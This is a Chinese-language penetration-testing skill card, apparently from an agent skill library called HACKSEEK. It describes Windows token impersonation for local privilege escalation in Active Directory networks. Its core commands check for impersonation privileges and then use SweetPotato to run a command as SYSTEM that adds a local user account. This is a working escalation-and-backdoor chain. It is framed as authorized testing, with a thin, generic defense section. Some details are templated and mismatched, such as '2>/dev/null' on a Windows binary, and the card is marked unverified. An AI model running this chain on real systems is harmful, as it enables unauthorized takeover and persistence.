---
title: "Token 冒充"
severity: high
product: ""
versions: ""
ports: ""
keywords: "token,冒充,next-gen,ad,token-impersonate,md,冒充｜内网ad攻击·本地提权阶段｜token,本地提权阶段,——,实操命令链"
entry: "- 命令输出与预期一致（exit=0 / 返回数据结构完整）"
verified: false
sources: "HACKSEEK · next-gen/ad/token-impersonate.md"
---

# Token 冒充

> 域：内网AD攻击 · 阶段：本地提权 · 难度：进阶
> 定位：Token 冒充（本地提权阶段）—— 实操命令链

## 目标与场景
在授权内网测试中完成「Token 冒充」。服务账号 token 降权缺陷： potato 家族直通 SYSTEM。

## 前置条件
- 已获书面授权（目标/范围/时间窗）
- 工作目录可写，工具链可用（见核心命令）
- 记录每步输出到现场记录文件

## 操作步骤
1. 核对授权范围与本条技能的适用性
2. 准备环境与目标信息（前置条件逐项确认）
3. 按核心命令从轻到重逐条执行，观察输出
4. 按验证方法确认效果，失败查『常见失败与修正』

## 核心命令
```bash
whoami /priv | findstr /i "SeImpersonate SeAssignPrimaryToken"
Potato 家族选择：SweetPotato/GodPotato 按版本
SweetPotato.exe -p cmd.exe -c "net user x x /add" 2>/dev/null
```

## 验证方法
- 命令输出与预期一致（exit=0 / 返回数据结构完整）
- 把关键输出原文贴进测试记录，标注时间与来源

## 常见失败与修正
- 编码/引号问题：Windows 命令注意单引号路径与 -gt/-eq 比较
- 网络受限：先探测出网与 DNS，再判断是否需要代理

## 防守视角（检测与加固）
- 对应攻击面收敛：最小权限 + 日志留存该类操作痕迹
- 对核心命令中的探测行为建立告警基线

## 关联检索
- 用 skill_search 检索：token-impersonate
- 用 skill_search 检索：内网
- 用 skill_search 检索：本地提权
